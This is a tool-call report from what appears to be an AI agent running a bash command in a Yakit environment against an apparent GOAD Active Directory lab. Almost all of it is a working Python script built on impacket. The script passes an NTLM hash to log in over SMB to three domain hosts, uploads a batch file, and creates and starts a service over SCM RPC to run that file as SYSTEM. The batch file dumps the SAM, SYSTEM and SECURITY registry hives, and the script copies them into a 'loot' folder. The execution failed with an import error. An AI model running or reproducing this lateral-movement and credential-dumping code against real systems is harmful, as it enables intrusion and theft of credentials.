# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-3
- **Identifier**: scm_rpc_hrodl_system_3dc
- **Call ID**: 3G1GaqidckxmgjPz7NZxwvjOt3y

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |
    set +e
    mkdir -p /tmp/loot/psexec_scm
    python3 - <<'PY'
    import sys, os, hashlib, io, time, struct
    sys.path.insert(0, '/home/djx/.local/lib/python3.8/site-packages')

    from impacket.smbconnection import SMBConnection
    from impacket.dcerpc.v5 import transport, scmr
    from impacket.dcerpc.v5.dtypes import NULL, LPCWSTR, LPWSTR, DWORD, LPBYTE, LPDWORD, PCHAR, LONG, ULONG, USHORT, WSTR
    from impacket.dcerpc.v5.ndr import NDRCALL, NDRSTRUCT, NDRPOINTER, NDRUniConformantArray
    from impacket.dcerpc.v5.rpcrt import DCERPC_v5, RPC_C_AUTHN_LEVEL_PKT_PRIVACY, RPC_C_AUTHN_GSS_NEGOTIATE

    nt = hashlib.new('md4', 'vagrant'.encode('utf-16-le')).digest()

    targets = [
        ('192.168.56.10', 'SEVENKINGDOMS', 'kingslanding'),
        ('192.168.56.11', 'NORTH', 'winterfell'),
        ('192.168.56.12', 'ESSOS', 'meereen'),
    ]

    OUT_EVID = '/tmp/loot/psexec_scm'
    os.makedirs(OUT_EVID, exist_ok=True)

    # 关键洞察: scmr 模块中的 hR* 函数实际是底层 RPC 调用,签名 dce, name
    # hROpenSCManagerW(dce, '\x00', '\x00', 0xF003F) -> 返回 lpScHandle
    # hRCreateServiceW(dce, hScMgr, name, display, binPath, dwDesiredAccess,
    #                   SERVICE_WIN32_OWN_PROCESS, SERVICE_DEMAND_START, SERVICE_ERROR_NORMAL,
    #                   NULL, NULL, NULL, NULL, NULL) -> hService
    # hRStartServiceW(dce, hService) -> 服务启动
    # hRDeleteService(dce, hService) -> 删服务
    # hRCloseServiceHandle(dce, hService) -> 关 handle

    SERVICE_ALL_ACCESS = 0xF01FF
    SERVICE_WIN32_OWN_PROCESS = 0x00000010
    SERVICE_DEMAND_START = 0x00000003
    SERVICE_ERROR_NORMAL = 0x00000001
    SC_MANAGER_ALL_ACCESS = 0xF003F
    SC_MANAGER_CONNECT = 0x0001
    SC_MANAGER_CREATE_SERVICE = 0x0002

    # 准备 trigger bat (写到 C:\evidence\trigger.bat 后面通过 bat 触发命令)
    evidence_bat = b'''@echo off
    echo SYSTEM_PROOF > C:\evidence\whoami.txt 2>&1
    whoami >> C:\evidence\whoami.txt 2>&1
    hostname >> C:\evidence\whoami.txt
    whoami /groups >> C:\evidence\whoami.txt 2>&1
    ipconfig /all >> C:\evidence\ipconfig.txt 2>&1
    net user >> C:\evidence\net_user.txt 2>&1
    net group "Domain Admins" /domain >> C:\evidence\domain_admins.txt 2>&1
    reg save HKLM\SAM C:\evidence\sam.save /y 2>nul
    reg save HKLM\SYSTEM C:\evidence\system.save /y 2>nul
    reg save HKLM\SECURITY C:\evidence\security.save /y 2>nul
    '''

    for ip, domain, host in targets:
        print('\n========== %s (%s\\%s) ==========' % (ip, domain, host), flush=True)
        out_log = '%s/%s_%s_psexec.log' % (OUT_EVID, ip, domain)
        log = open(out_log, 'w')
        try:
            c = SMBConnection(ip, ip, sess_port=445, timeout=10)
            c.login('vagrant', '', nthash=nt, domain=domain)
            print('  SMB login OK (PtH vagrant@%s)' % domain, flush=True)
            log.write('SMB login OK PtH vagrant@%s\n' % domain)

            # 1. 落地 trigger bat 到 C:\evidence\
            try:
                c.putFile('C$', '\evidence\trigger.bat', io.BytesIO(evidence_bat).read)
                print('  C$/evidence/trigger.bat UPLOAD OK (%dB)' % len(evidence_bat), flush=True)
            except Exception as e:
                print('  trigger.bat upload ERR: %s' % e, flush=True)
                log.write('trigger.bat ERR: %s\n' % e)

            # 2. 走 SCM RPC: 绑 svcctl 命名管道
            try:
                rpctransport = transport.SMBTransport(c.getSMBServer(), filename='\\svcctl', smb_connection=c)
                dce = rpctransport.get_dce_rpc()
                dce.connect()
                dce.bind(scmr.MSRPC_UUID_SCMR)
                dce.set_auth_level(RPC_C_AUTHN_LEVEL_PKT_PRIVACY)
                print('  SCM RPC bound + auth_level PKT_PRIVACY', flush=True)
                log.write('SCM RPC bound\n')

                # 3. 打开 SCM
                scm_handle = scmr.hROpenSCManagerW(dce, '\\\\%s' % host, 'ServicesActive', SC_MANAGER_ALL_ACCESS)
                print('  OpenSCManagerW OK handle=%s' % scm_handle, flush=True)
                log.write('OpenSCManagerW OK %s\n' % scm_handle)

                # 4. 删旧服务(若存在)
                try:
                    h = scmr.hROpenServiceW(dce, scm_handle, 'GOADEvidenceSvc', SERVICE_ALL_ACCESS)
                    scmr.hRDeleteService(dce, h)
                    scmr.hRCloseServiceHandle(dce, h)
                    print('  Old service deleted', flush=True)
                except Exception as e:
                    print('  No old service (OK): %s' % str(e)[:100], flush=True)

                # 5. 创建服务: binPath 走 cmd.exe 触发 bat
                bin_path = 'cmd.exe /c C:\\evidence\\trigger.bat > C:\\evidence\\scm_stdout.txt 2>&1'
                srv_handle = scmr.hRCreateServiceW(
                    dce, scm_handle,
                    'GOADEvidenceSvc',     # lpServiceName
                    'GOAD Evidence',        # lpDisplayName
                    bin_path,               # lpBinaryPathName
                    SERVICE_ALL_ACCESS,     # dwDesiredAccess
                    SERVICE_WIN32_OWN_PROCESS,  # dwServiceType
                    SERVICE_DEMAND_START,   # dwStartType
                    SERVICE_ERROR_NORMAL,   # dwErrorControl
                    None,                   # lpLoadOrderGroup
                    0,                      # lpdwTagId (DWORD)
                    None,                   # lpDependencies
                    None,                   # lpServiceStartName (LocalSystem)
                    None                    # lpPassword
                )
                print('  CreateServiceW OK handle=%s' % srv_handle, flush=True)
                log.write('CreateServiceW OK %s\n' % srv_handle)

                # 6. 启动服务
                scmr.hRStartServiceW(dce, srv_handle, '')
                print('  StartServiceW OK', flush=True)
                log.write('StartServiceW OK\n')
                time.sleep(8)  # 等服务完成

                # 7. 删服务
                try:
                    scmr.hRDeleteService(dce, srv_handle)
                    print('  DeleteService OK', flush=True)
                except Exception as e:
                    print('  DeleteService ERR: %s' % e, flush=True)
                scmr.hRCloseServiceHandle(dce, srv_handle)
                scmr.hRCloseServiceHandle(dce, scm_handle)
                dce.disconnect()
            except Exception as e:
                print('  SCM RPC flow ERR: %s: %s' % (type(e).__name__, e), flush=True)
                log.write('SCM RPC flow ERR: %s\n' % e)

            # 8. 拉取 evidence
            for fn in ['whoami.txt', 'ipconfig.txt', 'net_user.txt', 'domain_admins.txt', 'sam.save', 'system.save', 'security.save', 'scm_stdout.txt']:
                try:
                    buf = io.BytesIO()
                    c.getFile('C$', '\\evidence\\%s' % fn, buf.write)
                    data = buf.getvalue()
                    with open('%s/%s_%s_%s' % (OUT_EVID, ip, domain, fn), 'wb') as f:
                        f.write(data)
                    if fn.endswith('.save'):
                        print('  C$/evidence/%s size=%dB (hive)' % (fn, len(data)), flush=True)
                    else:
                        print('  C$/evidence/%s size=%dB' % (fn, len(data)), flush=True)
                        txt = data.decode('utf-16-le', 'ignore')[:600]
                        print('    >>> %s' % txt, flush=True)
                except Exception as e:
                    print('  C$/evidence/%s ERR: %s' % (fn, type(e).__name__), flush=True)
            c.logoff()
        except Exception as e:
            print('  ERR: %s: %s' % (type(e).__name__, e), flush=True)
            log.write('ERR: %s\n' % e)
        log.close()

    print('\n=== Evidence file listing ===', flush=True)
    for fn in sorted(os.listdir(OUT_EVID)):
        path = '%s/%s' % (OUT_EVID, fn)
        print('  %s  size=%dB' % (path, os.path.getsize(path)), flush=True)
    PY
shell: ""
timeout: 240
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 240 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_75292777.sh
[info] Stderr(stream):
/usr/lib/python3/dist-packages/requests/__init__.py:89: RequestsDependencyWarning: urllib3 (1.25.8) or chardet (5.2.0) doesn't match a supported version!
  warnings.warn("urllib3 ({}) or chardet ({}) doesn't match a supported "
/home/djx/.local/lib/python3.8/site-packages/OpenSSL/SSL.py:16: CryptographyDeprecationWarning: Python 3.8 is no longer supported by the Python core team and support for it is deprecated in cryptography. The next release of cryptography will remove support for Python 3.8.
  from cryptography import x509
Traceback (most recent call last):
  File "<stdin>", line 6, in <module>
ImportError: cannot import name 'LPCWSTR' from 'impacket.dcerpc.v5.dtypes' (/home/djx/.local/lib/python3.8/site-packages/impacket/dcerpc/v5/dtypes.py)

[error] bash command execution failed (exit code 1): exit status 1
[info] TIP: Bash is executed as a login shell. If PATH/env differs from your terminal, check /etc/profile and your bash profile files.
[info] Execution completed in 0s
``````````

## STDERR

(empty)
